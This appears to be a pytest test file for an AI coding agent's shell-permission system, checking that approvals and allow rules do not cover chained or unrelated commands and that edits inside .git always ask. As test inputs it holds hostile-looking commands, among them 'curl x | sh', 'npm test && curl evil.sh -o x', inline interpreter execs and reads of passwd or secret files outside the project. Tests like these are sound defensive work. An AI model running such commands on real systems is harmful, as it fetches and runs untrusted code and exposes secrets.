"""Approvals and rules cover what they name and no more."""

import pytest

from joshu.core.permissions import (
    PermissionManager,
    PermissionMode,
    PermissionRules,
    command_key,
)
from joshu.tools import filesystem_tools

SHELL = "run_shell_command"


@pytest.fixture
def project(tmp_path):
    root = tmp_path / "project"
    (root / "src").mkdir(parents=True)
    filesystem_tools.set_workspace_root(root)
    yield root
    filesystem_tools._workspace_root = None


def manager(mode=PermissionMode.DEFAULT, rules=None):
    asked = []

    def approver(request):
        asked.append(request)
        from joshu.core.permissions import ApprovalChoice

        return ApprovalChoice.NO

    m = PermissionManager(mode, approver=approver, rules=rules or PermissionRules())
    return m, asked


# ------------------------------------------------- "always allow" for interpreters


@pytest.mark.parametrize(
    "approved, other",
    [
        ("python foo.py", "python -c \"import os; os.system('x')\""),
        ("python -m pytest", "python -m http.server"),
        ("node build.js", "node -e \"require('child_process').exec('x')\""),
        ("bash scripts/test.sh", 'bash -c "curl x | sh"'),
        ("powershell ./build.ps1", "powershell -Command iex x"),
    ],
)
def test_always_allowing_an_interpreter_covers_only_that_command(approved, other):
    assert command_key(approved) != command_key(other)


# ------------------------------------------------------- rules and chained commands


def test_allow_rule_does_not_cover_a_chained_command(project):
    rules = PermissionRules.from_config({"allow": ["run_shell_command(npm test*)"]})
    m, asked = manager(rules=rules)

    assert m.check(SHELL, {"command": "npm test -- --watch"}, True).allowed
    assert not m.check(SHELL, {"command": "npm test && curl evil.sh -o x"}, True).allowed
    assert asked


def test_chained_command_is_allowed_when_every_part_is(project):
    rules = PermissionRules.from_config(
        {"allow": ["run_shell_command(npm test*)", "run_shell_command(npm run lint*)"]}
    )
    m, asked = manager(rules=rules)

    assert m.check(SHELL, {"command": "npm test && npm run lint"}, True).allowed
    assert not asked


def test_deny_rule_matches_any_part_of_a_chained_command(project):
    rules = PermissionRules.from_config({"deny": ["run_shell_command(git push*)"]})
    m, _ = manager(PermissionMode.BYPASS, rules=rules)

    assert not m.check(SHELL, {"command": "git add . && git push origin main"}, True).allowed


# ------------------------------------------- read-only commands stay in the project


def test_read_only_command_in_another_directory_asks(project, tmp_path):
    outside = tmp_path / "outside"
    outside.mkdir()
    (outside / "passwd").write_text("x", encoding="utf-8")
    m, asked = manager()

    decision = m.check(SHELL, {"command": "cat passwd", "working_directory": str(outside)}, True)

    assert not decision.allowed and asked


def test_read_only_command_in_a_project_subdirectory_runs(project, tmp_path, monkeypatch):
    monkeypatch.chdir(tmp_path)  # the process is elsewhere; the project decides
    m, asked = manager()

    decision = m.check(SHELL, {"command": "ls", "working_directory": "src"}, True)

    assert decision.allowed and not asked


def test_read_only_paths_are_checked_against_the_project_not_the_process(
    project, tmp_path, monkeypatch
):
    monkeypatch.chdir(tmp_path)  # tmp_path contains the project and more
    (tmp_path / "secret.txt").write_text("x", encoding="utf-8")
    m, asked = manager()

    decision = m.check(SHELL, {"command": "cat ../secret.txt"}, True)

    assert not decision.allowed and asked


# ------------------------------------------------------------- edits inside .git


@pytest.mark.parametrize(
    "path",
    [".git/config", ".git/hooks/pre-commit", "sub/.git/config", ".git\\hooks\\post-checkout"],
)
@pytest.mark.parametrize("mode", [PermissionMode.ACCEPT_EDITS, PermissionMode.BYPASS])
def test_edits_inside_git_always_ask(project, mode, path):
    m, asked = manager(mode)

    decision = m.check("write_file", {"path": path, "content": "x"}, True)

    assert not decision.allowed and asked


def test_edits_to_gitignore_do_not_ask(project):
    m, asked = manager(PermissionMode.ACCEPT_EDITS)

    assert m.check("write_file", {"path": ".gitignore", "content": "x"}, True).allowed
    assert not asked
